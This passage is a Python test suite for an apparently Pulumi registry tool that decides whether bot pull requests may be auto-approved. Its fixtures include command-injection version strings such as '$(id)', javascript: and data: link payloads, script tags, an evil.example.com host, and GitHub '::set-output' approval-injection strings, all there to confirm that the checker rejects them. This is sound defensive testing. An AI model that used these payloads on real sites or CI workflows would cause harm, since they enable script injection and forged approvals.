        removed = {k: v for k, v in STRIPE_AFTER.items() if k != "category"}
        self.assertIn("`category`", str(self.refusal(STRIPE_BEFORE, removed)))

    def test_an_odd_field_name_is_not_echoed(self) -> None:
        refusal = str(self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "a`b @team": 1}))
        self.assertIn("unusual name", refusal)
        self.assertNotIn("@team", refusal)

    def test_a_version_that_is_not_semver_is_left_for_a_person(self) -> None:
        for version in ("1.2.4;id", "1.2.4 ", "$(id)", "`id`", "1.2.4\n", "'1.2.4'", "1.2", "latest", "01.2.3", ""):
            after = {**STRIPE_AFTER, "version": version}
            self.assertIn("semantic version", str(self.refusal(STRIPE_BEFORE, after)), repr(version))
        self.assertIsNotNone(self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "version": 1.2}))

    def test_a_schema_url_with_a_segment_added_or_dropped_is_left_for_a_person(self) -> None:
        moved = STRIPE_AFTER["schema_file_url"]
        for url in (moved + "/extra", moved.rsplit("/", 1)[0]):
            refusal = self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "schema_file_url": url})
            self.assertEqual(refusal, "`schema_file_url` moved to a different host or path", url)

    def test_a_commit_sha_may_only_be_swapped_for_another(self) -> None:
        url = "https://raw.githubusercontent.com/pulumi/pulumi-hcl/{}/registry/schema.json"
        before = {"version": "0.20.5", "schema_file_url": url.format("a" * 40), "updated_on": 1}
        for segment in ("main", "0.20.6x"):
            after = {"version": "0.20.6", "schema_file_url": url.format(segment), "updated_on": 2}
            self.assertEqual(self.refusal(before, after),
                             "`schema_file_url` changed more than the version in its path", segment)
        before_tag = {**before, "schema_file_url": url.format("main")}
        after_sha = {"version": "0.20.6", "schema_file_url": url.format("b" * 40), "updated_on": 2}
        self.assertEqual(self.refusal(before_tag, after_sha),
                         "`schema_file_url` changed more than the version in its path")

    def test_a_schema_url_change_without_a_new_version_is_left_for_a_person(self) -> None:
        url = "https://raw.githubusercontent.com/pulumi/pulumi-hcl/{}/registry/schema.json"
        before = {"version": "0.20.5", "schema_file_url": url.format("a" * 40), "updated_on": 1}
        after = {**before, "schema_file_url": url.format("b" * 40), "updated_on": 2}
        self.assertEqual(self.refusal(before, after), "`schema_file_url` changed without a new `version`")

    def test_a_change_of_type_or_an_added_null_counts_as_a_change(self) -> None:
        for before_value, after_value in ((False, 0), (True, 1), (1, 1.0)):
            before = {**STRIPE_BEFORE, "featured": before_value}
            after = {**STRIPE_AFTER, "featured": after_value}
            self.assertIn("`featured`", str(self.refusal(before, after)), (before_value, after_value))
        self.assertIn("`featured`", str(self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "featured": None})))

    def test_a_schema_url_that_moves_is_left_for_a_person(self) -> None:
        base = STRIPE_BEFORE["schema_file_url"]
        for url in (base.replace("raw.githubusercontent.com", "evil.example.com").replace("v1.2.3", "v1.2.4"),
                    base.replace("stripe/pulumi-stripe", "stripe/pulumi-stripe2").replace("v1.2.3", "v1.2.4"),
                    base.replace("/stripe/pulumi-stripe/", "/evil/pulumi-stripe/").replace("v1.2.3", "v1.2.4"),
                    base.replace("v1.2.3", "v1.2.4").replace("schema.json", "other.json"),
                    base.replace("v1.2.3", "v1.2.4") + "?x=1",
                    base.replace("v1.2.3", "v1.2.4").replace("https://", "http://"),
                    base.replace("v1.2.3", "v1.2.4").replace("provider/", "provider/extra/")):
            self.assertIsNotNone(self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "schema_file_url": url}), url)

    def test_a_schema_url_added_or_not_text_is_left_for_a_person(self) -> None:
        before = {k: v for k, v in STRIPE_BEFORE.items() if k != "schema_file_url"}
        self.assertIsNotNone(self.refusal(before, STRIPE_AFTER))
        self.assertIsNotNone(self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "schema_file_url": ["x"]}))

    def test_a_bad_timestamp_is_left_for_a_person(self) -> None:
        for stamp in ("1797289585", True, None, 1797289585.0):
            refusal = self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "updated_on": stamp})
            self.assertEqual(refusal, "`updated_on` isn't a timestamp", stamp)
        refusal = self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "updated_on": 1797000000})
        self.assertEqual(refusal, "`updated_on` moved backwards")

    def test_unreadable_yaml_is_left_for_a_person(self) -> None:
        self.assertIsNotNone(self.refusal(None, STRIPE_AFTER))
        self.assertIsNotNone(self.refusal(STRIPE_BEFORE, "version: 1"))


class LineRefusalTests(unittest.TestCase):
    refusal = staticmethod(bot_update.line_refusal)
    BEFORE = ("name: stripe\ntitle: Stripe\npublisher: Stripe\n"
              "schema_file_url: https://raw.githubusercontent.com/stripe/pulumi-stripe/v1.2.3/provider/schema.json\n"
              "updated_on: 1797261388\nversion: v1.2.3\n")
    AFTER = BEFORE.replace("v1.2.3", "v1.2.4").replace("1797261388", "1797289585")

    def test_a_version_update_passes(self) -> None:
        self.assertIsNone(self.refusal(self.BEFORE, self.AFTER))
        self.assertIsNone(self.refusal(self.BEFORE, self.BEFORE.replace("1797261388", "1797300000")))

    def test_any_other_line_change_is_left_for_a_person(self) -> None:
        refusal = "a line other than `version`, `schema_file_url` or `updated_on` changed"
        for after in (self.AFTER.replace("title: Stripe", "title: Stripe "),
                      self.AFTER + "# note\n",
                      self.AFTER.replace("name: stripe\n", ""),
                      self.AFTER.replace("name: stripe\n", "name: stripe\n  version: v9.9.9\n"),
                      self.AFTER.replace("title: Stripe\n", "title: Stripe\r\n")):
            self.assertEqual(self.refusal(self.BEFORE, after), refusal, after)

    def test_a_version_line_that_isnt_one_plain_line_is_left_for_a_person(self) -> None:
        refusal = "`version`, `schema_file_url` or `updated_on` isn't a single plain line"
        for line in ('version: "v1.2.4"', "version: v1.2.4 # x", "version: &v v1.2.4", "version: !!str v1.2.4",
                     "version: |", "version:", "version:  v1.2.4", "version: v1.2.4\nversion: v1.2.4",
                     "version: [v1.2.4]", "version: -v1.2.4", "version: v1.2.4\r"):
            after = self.AFTER.replace("version: v1.2.4", line)
            self.assertEqual(self.refusal(self.BEFORE, after), refusal, line)

    def test_a_before_text_that_isnt_plain_is_left_for_a_person(self) -> None:
        before = self.BEFORE.replace("version: v1.2.3", 'version: "v1.2.3"')
        self.assertEqual(self.refusal(before, self.AFTER),
                         "a line other than `version`, `schema_file_url` or `updated_on` changed")

    def test_an_added_version_line_passes(self) -> None:
        before = self.BEFORE.replace("updated_on: 1797261388\n", "")
        self.assertIsNone(self.refusal(before, self.AFTER))


class AutoApproveTests(unittest.TestCase):
    refusal = staticmethod(bot_update.auto_approve_refusal)

    def test_a_version_update_is_approved(self) -> None:
        self.assertIsNone(self.refusal([_file(YAML), _file(INDEX), _file(INSTALL)]))
        self.assertIsNone(self.refusal([_file(YAML), _file(INDEX)]))
        self.assertIsNone(self.refusal([_file(YAML)]))

    def test_an_update_may_add_an_install_page(self) -> None:
        self.assertIsNone(self.refusal([_file(YAML), _file(INDEX), _file(INSTALL, "added")]))

    def test_a_new_package_is_left_for_a_person(self) -> None:
        refusal = self.refusal([_file(YAML, "added"), _file(INDEX, "added")])
        self.assertIsNotNone(refusal)
        self.assertIn("stripe.yaml", str(refusal))

    def test_a_removed_or_renamed_file_is_left_for_a_person(self) -> None:
        for status in ("removed", "renamed"):
            self.assertIsNotNone(self.refusal([_file(YAML, status)]), status)
            self.assertIsNotNone(self.refusal([_file(YAML), _file(INDEX, status)]), status)

    def test_an_added_landing_page_is_left_for_a_person(self) -> None:
        self.assertIsNotNone(self.refusal([_file(YAML), _file(INDEX, "added")]))

    def test_any_other_file_is_left_for_a_person(self) -> None:
        for other in (".github/workflows/push.yml", "scripts/ci/build.sh", "Makefile",
                      "themes/default/content/registry/packages/stripe/guides/x.md",
                      "themes/default/data/registry/packages/stripe.yml",
                      "themes/default/data/registry/packages/Stripe.yaml",
                      "themes/default/data/registry/packages/nested/stripe.yaml"):
            self.assertIsNotNone(self.refusal([_file(YAML), _file(other)]), other)

    def test_two_packages_are_left_for_a_person(self) -> None:
        refusal = self.refusal([_file(YAML), _file("themes/default/data/registry/packages/aws.yaml")])
        self.assertIn("more than one package", str(refusal))
        self.assertIsNotNone(self.refusal([_file(YAML), _file(INDEX.replace("stripe", "aws"))]))

    def test_a_page_without_its_yaml_is_left_for_a_person(self) -> None:
        self.assertIsNotNone(self.refusal([_file(INDEX)]))

    def test_no_files_or_too_many_are_left_for_a_person(self) -> None:
        self.assertIsNotNone(self.refusal([]))
        self.assertIsNotNone(self.refusal([_file(YAML), _file(INDEX), _file(INSTALL), _file(INDEX)]))

    def test_a_page_that_adds_html_or_a_shortcode_is_left_for_a_person(self) -> None:
        for added in ('<script src="https://example.com/x.js"></script>', "<!-- note -->", "++<b>x</b>",
                      "</div>", '{{< notes type="info" >}}', "{{% notes %}}", "text <img src=x>"):
            patch = f"@@ -1,1 +1,2 @@\n Intro\n+{added}"
            for page in (INDEX, INSTALL):
                refusal = self.refusal([_file(YAML), _file(page, patch=patch)])
                self.assertIn("adds HTML or a Hugo shortcode", str(refusal), added)

    def test_html_on_removed_or_unchanged_lines_is_fine(self) -> None:
        patch = "@@ -1,2 +1,2 @@\n <div>kept</div>\n-<b>old</b>\n+Plain text, 1 < 2 and {{ not a shortcode }}"
        self.assertIsNone(self.refusal([_file(YAML), _file(INDEX, patch=patch)]))

    def test_a_page_without_a_diff_is_left_for_a_person(self) -> None:
        page = _file(INDEX)
        del page["patch"]
        self.assertIn("didn't return the diff", str(self.refusal([_file(YAML), page])))

    def _run(self, files: list[dict[str, Any]], after: dict[str, Any] | str | None = None,
             before_ref: str = BEFORE_SHA, after_ref: str = AFTER_SHA,
             pages: dict[tuple[str, str], str] | None = None) -> tuple[int, list[tuple[str, str]]]:
        loads: list[tuple[str, str]] = []
        pages = pages or {}

        def load(path: str, ref: str) -> str:
            loads.append((path, ref))
            if path.endswith(".md"):
                return pages.get((path, ref), _page(version="v1.2.3" if ref == BEFORE_SHA else "v1.2.4"))
            if ref == BEFORE_SHA:
                return _yaml_text(STRIPE_BEFORE)
            return after if isinstance(after, str) else _yaml_text(after or STRIPE_AFTER)

        def no_lookup(slug: str, tag: str) -> str | None:
            raise AssertionError("no tag lookup expected")

        with tempfile.TemporaryDirectory() as scratch:
            listed = Path(scratch) / "files.json"
            listed.write_text(json.dumps(files))
            args = argparse.Namespace(files=str(listed), before=before_ref, after=after_ref)
            with contextlib.redirect_stdout(io.StringIO()):
                return cli.run_auto_approve_check(args, load=load, tag_commit=no_lookup), loads

    def test_the_cli_runs_the_field_check(self) -> None:
        url = str(STRIPE_AFTER["schema_file_url"])
        for after in ({**STRIPE_AFTER, "schema_file_url": url.replace("raw.githubusercontent.com", "example.com")},
                      {**STRIPE_AFTER, "version": "latest"}):
            self.assertEqual(self._run([_file(YAML)], after)[0], 1, after)

    def test_the_cli_checks_a_pinned_commit_against_its_tag(self) -> None:
        def load(path: str, ref: str) -> str:
            return _yaml_text(HCL_BEFORE if ref == BEFORE_SHA else HCL_AFTER)

        with tempfile.TemporaryDirectory() as scratch:
            listed = Path(scratch) / "files.json"
            listed.write_text(json.dumps([_file(YAML)]))
            args = argparse.Namespace(files=str(listed), before=BEFORE_SHA, after=AFTER_SHA)
            for tagged, expected in ((HCL_SHA, 0), ("c" * 40, 1), (None, 1)):
                with contextlib.redirect_stdout(io.StringIO()):
                    code = cli.run_auto_approve_check(args, load=load, tag_commit=lambda slug, tag: tagged)
                self.assertEqual(code, expected, tagged)

    def test_the_cli_exits_nonzero_on_a_refusal(self) -> None:
        self.assertEqual(self._run([_file(YAML), _file(".github/workflows/push.yml")])[0], 1)
        code, loads = self._run([_file(YAML), _file(INDEX)])
        self.assertEqual(code, 0)
        self.assertEqual(loads, [(YAML, BEFORE_SHA), (YAML, AFTER_SHA), (INDEX, BEFORE_SHA), (INDEX, AFTER_SHA)])

    def test_a_missing_markdown_parser_is_a_refusal(self) -> None:
        with patch.dict(sys.modules, {"markdown_it": None}):
            self.assertEqual(self._run([_file(YAML), _file(INDEX)])[0], 1)

    def test_the_cli_runs_the_page_check(self) -> None:
        redirected = _page(version="v1.2.4", extra="redirect_to: https://example.com/\n")
        self.assertEqual(self._run([_file(YAML), _file(INDEX)], pages={(INDEX, AFTER_SHA): redirected})[0], 1)
        added = [_file(YAML), _file(INSTALL, status="added")]
        code, loads = self._run(added, pages={(INSTALL, AFTER_SHA): _page(fence="")})
        self.assertEqual(code, 0)
        self.assertNotIn((INSTALL, BEFORE_SHA), loads)

    def test_the_cli_refuses_a_field_change_the_file_list_allows(self) -> None:
        self.assertEqual(self._run([_file(YAML), _file(INDEX)], {**STRIPE_AFTER, "publisher": "someone"})[0], 1)
        self.assertEqual(self._run([_file(YAML), _file(INDEX)], {**STRIPE_AFTER, "version": "1.2.4;id"})[0], 1)

    def test_the_cli_refuses_a_text_change_the_parsed_fields_hide(self) -> None:
        after = _yaml_text(STRIPE_AFTER)
        self.assertEqual(self._run([_file(YAML)], after)[0], 0)
        for changed in (after + "# a comment\n", after.replace("version: v1.2.4", "version: v1.2.3\nversion: v1.2.4"),
                        after.replace("version: v1.2.4", "version: 'v1.2.4'")):
            self.assertEqual(self._run([_file(YAML)], changed)[0], 1, changed)

    def test_the_cli_refuses_without_commits_to_compare(self) -> None:
        code, loads = self._run([_file(YAML), _file(INDEX)], before_ref="")
        self.assertEqual(code, 1)
        self.assertEqual(loads, [])
        code, loads = self._run([_file(YAML), _file(INDEX)], after_ref="HEAD")
        self.assertEqual(code, 1)
        self.assertEqual(loads, [])

    def test_the_cli_keeps_a_refusal_on_one_line(self) -> None:
        out = io.StringIO()
        with tempfile.TemporaryDirectory() as scratch:
            listed = Path(scratch) / "files.json"
            listed.write_text(json.dumps([_file(YAML), _file("x\n::set-output name=approve::true")]))
            args = argparse.Namespace(files=str(listed), before=BEFORE_SHA, after=AFTER_SHA)
            with contextlib.redirect_stdout(out):
                self.assertEqual(cli.run_auto_approve_check(args), 1)
        self.assertEqual(len(out.getvalue().splitlines()), 1)
        self.assertNotIn("\n::", out.getvalue())

    def test_the_cli_does_not_echo_a_parser_error(self) -> None:
        def unparseable(path: str, ref: str) -> str:
            return "version: [\n\t::set-output name=approve::true\n"

        err = io.StringIO()
        with tempfile.TemporaryDirectory() as scratch:
            listed = Path(scratch) / "files.json"
            listed.write_text(json.dumps([_file(YAML)]))
            args = argparse.Namespace(files=str(listed), before=BEFORE_SHA, after=AFTER_SHA)
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
                self.assertEqual(cli.run_auto_approve_check(args, load=unparseable), 1)
        self.assertNotIn("set-output", err.getvalue())

    def test_the_cli_refuses_when_a_read_is_cut_short(self) -> None:
        def cut_short(path: str, ref: str) -> str:
            raise http.client.IncompleteRead(b"")

        with tempfile.TemporaryDirectory() as scratch:
            listed = Path(scratch) / "files.json"
            listed.write_text(json.dumps([_file(YAML)]))
            args = argparse.Namespace(files=str(listed), before=BEFORE_SHA, after=AFTER_SHA)
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(cli.run_auto_approve_check(args, load=cut_short), 1)

    def test_the_cli_refuses_when_the_yaml_cannot_be_read(self) -> None:
        def unreadable(path: str, ref: str) -> str:
            raise urllib.error.URLError("down")

        with tempfile.TemporaryDirectory() as scratch:
            listed = Path(scratch) / "files.json"
            listed.write_text(json.dumps([_file(YAML)]))
            args = argparse.Namespace(files=str(listed), before=BEFORE_SHA, after=AFTER_SHA)
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(cli.run_auto_approve_check(args, load=unreadable), 1)

    def _run_script(self, gh_exit: int = 0, check_exit: int = 0,
                    commits: list[dict[str, Any]] | None = None, total: int | None = None) -> tuple[int, str, str]:
        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch)
            (root / "bin").mkdir()
            gh = root / "bin" / "gh"
            listed = [{"sha": AFTER_SHA, "parents": [{"sha": BEFORE_SHA}]}] if commits is None else commits
            compare = json.dumps({"files": [_file(YAML)], "merge_base_commit": {"sha": BEFORE_SHA},
                                  "commits": listed, "total_commits": len(listed) if total is None else total})
            (root / "bin" / "compare.json").write_text(compare)
            gh.write_text(f"#!/bin/sh\ncat '{root / 'bin' / 'compare.json'}'\nexit {gh_exit}\n")
            gh.chmod(0o755)
            script = root / "auto-approve-check.sh"
            script.write_text((Path(__file__).resolve().parent / "auto-approve-check.sh").read_text())
            script.chmod(0o755)
            (root / "cli.py").write_text(
                "import sys\nprint(' '.join(sys.argv[1:]))\n"
                f"sys.exit({check_exit})\n")
            output = root / "output"
            output.write_text("")
            env = {**os.environ, "PATH": f"{root / 'bin'}:{os.environ['PATH']}", "RUNNER_TEMP": scratch,
                   "GITHUB_OUTPUT": str(output), "GITHUB_REPOSITORY": "pulumi/registry"}
            done = subprocess.run([str(script), "master", AFTER_SHA], env=env, capture_output=True, text=True)
            return done.returncode, done.stdout, output.read_text()

    def test_the_check_script_approves_only_when_the_check_passes(self) -> None:
        code, stdout, output = self._run_script()
        self.assertEqual((code, output), (0, "approve=true\n"))
        self.assertIn(f"--before {BEFORE_SHA} --after {AFTER_SHA}", stdout)
        code, _, output = self._run_script(check_exit=1)
        self.assertEqual((code, output), (0, "approve=false\n"))

    def test_the_check_script_refuses_merge_commits_and_unlisted_commits(self) -> None:
        merge = [{"sha": AFTER_SHA, "parents": [{"sha": BEFORE_SHA}, {"sha": "c" * 40}]}]
        code, stdout, output = self._run_script(commits=merge)
        self.assertEqual((code, output), (0, "approve=false\n"))
        self.assertNotIn("auto-approve-check --files", stdout)
        self.assertEqual(self._run_script(total=300)[2], "approve=false\n")

    def test_the_check_script_fails_without_approving_when_gh_fails(self) -> None:
        code, _, output = self._run_script(gh_exit=1)
        self.assertNotEqual(code, 0)
        self.assertNotIn("approve=true", output)

    def test_the_check_script_uses_a_fresh_stop_token(self) -> None:
        tokens = []
        for _ in range(2):
            stdout = self._run_script()[1]
            match = re.search(r"^::stop-commands::([0-9a-f]+)$", stdout, re.M)
            assert match is not None
            self.assertEqual(len(match[1]), 32)
            self.assertIn(f"::{match[1]}::", stdout)
            tokens.append(match[1])
        self.assertNotEqual(tokens[0], tokens[1])

    def test_the_check_script_stops_workflow_commands_around_the_check(self) -> None:
        script = (Path(__file__).resolve().parent / "auto-approve-check.sh").read_text()
        stop, resume = script.index('echo "::stop-commands::$stop_token"'), script.index('echo "::$stop_token::"')
        check = script.index("auto-approve-check --files")
        self.assertLess(stop, check)
        self.assertLess(check, resume)
        self.assertLess(resume, script.index('>> "$GITHUB_OUTPUT"'))
        self.assertIn('--before "$merge_base" --after "$head_sha"', script)

    def test_the_pr_workflow_checks_from_the_base_branch_and_cannot_approve(self) -> None:
        workflow = _workflow("auto-approve-for-auto-merge.yml")
        self.assertEqual(workflow["name"], CHECK_WORKFLOW_NAME)
        self.assertEqual(workflow["on"] if "on" in workflow else workflow[True], "pull_request")
        self.assertEqual(workflow["permissions"], {})
        job = workflow["jobs"]["check"]
        self.assertEqual(job["permissions"], {"contents": "read"})
        self.assertNotIn("environment", job)
        steps = job["steps"]
        checkout = next(s for s in steps if str(s.get("uses", "")).startswith("actions/checkout@"))
        self.assertEqual(checkout["with"]["ref"], "${{ github.event.pull_request.base.sha }}")
        self.assertFalse(checkout["with"]["persist-credentials"])
        runs = [s.get("run", "") for s in steps]
        self.assertFalse(any("event=APPROVE" in r for r in runs))
        check = next(i for i, r in enumerate(runs) if "auto-approve-check.sh" in r)
        self.assertEqual(steps[check].get("id"), "check")
        self.assertIn('auto-approve-check.sh "$BASE_REF" "$HEAD_SHA"', runs[check])
        self.assertEqual(steps[check]["env"]["BASE_REF"], "${{ github.event.pull_request.base.ref }}")
        self.assertNotIn("${{", runs[check])
        hold = next(i for i, r in enumerate(runs) if "exit 1" in r)
        self.assertEqual(steps[hold].get("if"), "steps.check.outputs.approve != 'true'")
        for condition in ("github.event.pull_request.user.login == 'pulumi-bot'",
                          "github.event.sender.login == 'pulumi-bot'",
                          "github.event.pull_request.head.repo.full_name == github.repository",
                          "endsWith(github.event.pull_request.head.ref, '/publish-metadata')"):
            self.assertIn(condition, job["if"])

    def test_the_approver_runs_from_master_and_checks_again_before_approving(self) -> None:
        workflow = _workflow("approve-bot-update.yml")
        trigger = workflow["on"] if "on" in workflow else workflow[True]
        self.assertEqual(trigger, {"workflow_run": {"workflows": [CHECK_WORKFLOW_NAME, "Pull request"],
                                                    "types": ["completed"]}})
        self.assertEqual(workflow["permissions"], {})
        self.assertEqual(sorted(workflow["jobs"]), ["approve", "verify"])
        verify, approve = workflow["jobs"]["verify"], workflow["jobs"]["approve"]

        self.assertNotIn("environment", verify)
        self.assertEqual(verify["permissions"], {"actions": "read", "contents": "read", "pull-requests": "read"})
        for condition in ("github.event.workflow_run.conclusion == 'success'",
                          "github.event.workflow_run.event == 'pull_request'",
                          "github.event.workflow_run.actor.login == 'pulumi-bot'",
                          "github.event.workflow_run.head_repository.full_name == github.repository",
                          "endsWith(github.event.workflow_run.head_branch, '/publish-metadata')"):
            self.assertIn(condition, verify["if"])
        steps = verify["steps"]
        checkouts = [s for s in steps if str(s.get("uses", "")).startswith("actions/checkout@")]
        self.assertEqual(len(checkouts), 1)
        self.assertEqual(checkouts[0]["with"]["ref"], "${{ github.event.repository.default_branch }}")
        self.assertFalse(checkouts[0]["with"]["persist-credentials"])
        ids = [s.get("id") for s in steps]
        find, publish, check = ids.index("pr"), ids.index("publish"), ids.index("check")
        self.assertLess(find, publish)
        self.assertLess(publish, check)
        self.assertIn("publish-check", steps[publish]["run"])
        self.assertEqual(steps[check]["if"], "steps.publish.outputs.ready == 'true'")
        self.assertIn("bot-update-pr", steps[find]["run"])
        self.assertIn("-f base=master", steps[find]["run"])
        self.assertIn('--head-sha "$HEAD_SHA"', steps[find]["run"])
        self.assertEqual(steps[find]["env"]["HEAD_SHA"], "${{ github.event.workflow_run.head_sha }}")
        self.assertEqual(steps[find]["env"]["HEAD_BRANCH"], "${{ github.event.workflow_run.head_branch }}")
        self.assertIn('auto-approve-check.sh master "$HEAD_SHA"', steps[check]["run"])
        self.assertEqual(steps[check]["env"]["HEAD_SHA"], "${{ github.event.workflow_run.head_sha }}")
        hold = next(i for i, s in enumerate(steps) if "exit 1" in s.get("run", ""))
        self.assertEqual(steps[hold].get("if"),
                         "steps.publish.outputs.ready == 'true' && steps.check.outputs.approve != 'true'")
        self.assertEqual(verify["outputs"], {"pr": "${{ steps.pr.outputs.pr }}",
                                             "approve": "${{ steps.check.outputs.approve }}"})
        self.assertNotIn("secrets.", str(verify))
        self.assertNotIn("event=APPROVE", str(verify))

        self.assertEqual(approve["needs"], "verify")
        self.assertEqual(approve["if"], "needs.verify.outputs.approve == 'true'")
        self.assertNotIn("environment", approve)
        self.assertEqual(approve["permissions"], {"id-token": "write"})
        self.assertNotIn("secrets.", str(approve))
        steps = approve["steps"]
        self.assertEqual(len(steps), 1)
        self.assertNotIn("uses", steps[0])
        self.assertEqual(steps[0]["env"], {"DEVOPS_BOT_URL": "${{ vars.DEVOPS_BOT_URL }}",
                                           "PR": "${{ needs.verify.outputs.pr }}",
                                           "HEAD_SHA": "${{ github.event.workflow_run.head_sha }}"})
        self.assertIn("audience=devops-bot", steps[0]["run"])
        self.assertIn("{pullRequest: $pr, commit: $commit}", steps[0]["run"])
        self.assertIn("/pull-requests/approvals", steps[0]["run"])
        self.assertEqual(workflow["concurrency"]["group"],
                         "approve-bot-update-${{ github.event.workflow_run.head_sha }}")
        self.assertFalse(workflow["concurrency"]["cancel-in-progress"])
        for job in (verify, approve):
            for step in job["steps"]:
                self.assertNotIn("${{", step.get("run", ""))


CHECK_WORKFLOW_NAME = "Check bot update"


def _workflow(name: str) -> dict[Any, Any]:
    workflow: dict[Any, Any] = yaml.safe_load((Path(__file__).resolve().parents[3] / ".github/workflows" / name)
                                              .read_text())
    return workflow


def _pr(**overrides: Any) -> dict[str, Any]:
    pr: dict[str, Any] = {
        "number": 42, "state": "open", "user": {"login": "pulumi-bot"},
        "head": {"sha": AFTER_SHA, "ref": "stripe/publish-metadata", "repo": {"full_name": "pulumi/registry"}},
        "base": {"sha": BEFORE_SHA, "ref": "master"},
    }
    for key, value in overrides.items():
        if key in ("head", "base"):
            pr[key] = {**pr[key], **value}
        else:
            pr[key] = value
    return pr


def _page(version: str = "v1.2.4", body: str = "", extra: str = "", title: str = "Stripe",
          fence: str = "```html\n<div>example</div>\n```\n") -> str:
    return ("---\n# WARNING: this file was fetched from https://raw.githubusercontent.com/stripe/pulumi-stripe/"
            f"{version}/docs/_index.md\n"
            f"edit_url: https://github.com/stripe/pulumi-stripe/blob/{version}/docs/_index.md\n"
            f"title: {title}\nmeta_desc: Stripe package.\nlayout: package\n{extra}---\n\n"
            "## Overview\n\nSee the [docs](https://stripe.com/docs) and [setup](/registry/packages/stripe/).\n\n"
            + fence + body)


class PageRefusalTests(unittest.TestCase):
    def refusal(self, before: str | None, after: str) -> str | None:
        return bot_update.page_refusal(INDEX, before, after)

    def test_a_version_update_of_the_page_passes(self) -> None:
        self.assertIsNone(self.refusal(_page("v1.2.3"), _page("v1.2.4", title="Stripe Provider")))
        self.assertIsNone(self.refusal(None, _page(fence="")))
        self.assertIn("adds HTML", str(self.refusal(None, _page())))

    def test_front_matter_beyond_title_description_and_edit_url_is_left_for_a_person(self) -> None:
        for extra in ("redirect_to: https://example.com/\n", "aliases: [/registry/packages/aws/]\n",
                      "url: /registry/packages/aws/\n", "cascade:\n  layout: x\n", "type: other\n"):
            self.assertIn("changes its front matter", str(self.refusal(_page("v1.2.3"), _page(extra=extra))), extra)
            self.assertIn("beyond the usual keys", str(self.refusal(None, _page(extra=extra))), extra)
        moved_layout = _page().replace("layout: package", "layout: overview")
        self.assertIn("layout", str(self.refusal(_page("v1.2.3"), moved_layout)))

    def test_a_repeated_or_unreadable_key_is_left_for_a_person(self) -> None:
        for extra in ("title: Other\n", "edit_url: javascript:alert(1)\n", "bad: [\n"):
            self.assertIn("couldn't be read or repeats", str(self.refusal(_page("v1.2.3"), _page(extra=extra))), extra)

    def test_odd_titles_and_edit_urls_are_left_for_a_person(self) -> None:
        self.assertIn("isn't text", str(self.refusal(_page("v1.2.3"), _page(title="[a, b]"))))
        bad_edit = _page().replace("edit_url: https://github.com/", "edit_url: https://example.com/")
        self.assertIn("isn't a GitHub link", str(self.refusal(_page("v1.2.3"), bad_edit)))

    def test_a_page_without_front_matter_is_left_for_a_person(self) -> None:
        self.assertIsNotNone(self.refusal(_page("v1.2.3"), "# Stripe\n"))
        self.assertIsNotNone(self.refusal("# Stripe\n", _page()))

    def test_unsafe_body_lines_are_left_for_a_person(self) -> None:
        for line in ("[x](javascript:alert(1))", "[x]( JavaScript:alert(1))", "[x](javascript&#58;alert(1))",
                     "![i](data:text/html;base64,AAAA)", "[ref]: vbscript:x", "[x](<javascript:x>)",
                     "<div>", "{{< notes >}}", "see javascript:void(0)"):
            self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=line + "\n"))), line)

    def test_safe_links_and_existing_markup_pass(self) -> None:
        body = "[a](https://x.example/p?q=1#h) [b](/registry/) [c](#anchor) [d](mailto:a@b.example) [e](./f.md)\n"
        self.assertIsNone(self.refusal(_page("v1.2.3"), _page(body=body)))
        old = _page("v1.2.3", body="<br>\n")
        self.assertIsNone(self.refusal(old, _page(body="<br>\n")))
        self.assertIsNotNone(self.refusal(old, _page(body="<br>\n<br>\n")))

    def test_removing_a_fence_that_exposes_markup_is_left_for_a_person(self) -> None:
        unfenced = _page().replace("```html\n", "").replace("```\n", "")
        self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), unfenced)))


    def test_lines_in_a_fence_inside_a_shortcode_are_still_checked(self) -> None:
        for line in ("[x](&#106;avascript:alert(1))", "<a href=\"x\">x</a>", "## Title {#id}"):
            body = ("{{% choosable language go %}}\n```go\n" + line + "\n\n" + line + "\n```\n"
                    "{{% /choosable %}}\n")
            old = _page("v1.2.3", body=body.replace(line, "x"))
            self.assertIn("adds HTML", str(self.refusal(old, _page(body=body))), line)

    def test_moving_an_existing_line_out_of_a_code_block_is_left_for_a_person(self) -> None:
        for line in ("[t](javascript&#x26;colon;alert(1))", "<script>alert(1)</script>", "x &amp; y"):
            fenced = "```\n" + line + "\n```\n"
            for after in (line + "\n", "    " + line + "\n", "{{% notes %}}\n" + line + "\n{{% /notes %}}\n"):
                old = _page("v1.2.3", body=fenced)
                self.assertIn("adds HTML", str(self.refusal(old, _page(body=after))), (line, after))

    def test_a_fence_split_by_a_shortcode_is_not_code_after_it(self) -> None:
        line = "[t](javascript&#x26;colon;alert(1))"
        old = _page("v1.2.3", body="```\n" + line + "\n```\n")
        new = _page(body="```\n{{% /choosable %}}\n" + line + "\n```\n")
        self.assertIn("adds HTML", str(self.refusal(old, new)))

    def test_an_existing_code_line_that_stays_in_code_passes(self) -> None:
        body = "{{% choosable language java %}}\n```xml\n<version>1.0</version>\n```\n{{% /choosable %}}\n"
        self.assertIsNone(self.refusal(_page("v1.2.3", body=body), _page(body=body)))

    def test_destinations_that_decode_to_a_reference_or_backslash_are_unsafe(self) -> None:
        for body in ("[t](javascript&#x26;colon;alert(1))\n", "[t](javascript\\&colon;alert(1))\n"):
            self.assertTrue(bot_update._unsafe_destinations(body), body)
        self.assertFalse(bot_update._unsafe_destinations("[t](https://x.example/?a=1&b=2)\n"))

    def test_a_fence_opener_commonmark_rejects_hides_nothing(self) -> None:
        for opener in ("```a`b", "````", "  ~~~"):
            body = f"{opener}\n[x](javascript:alert(1))\n"
            self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))), opener)

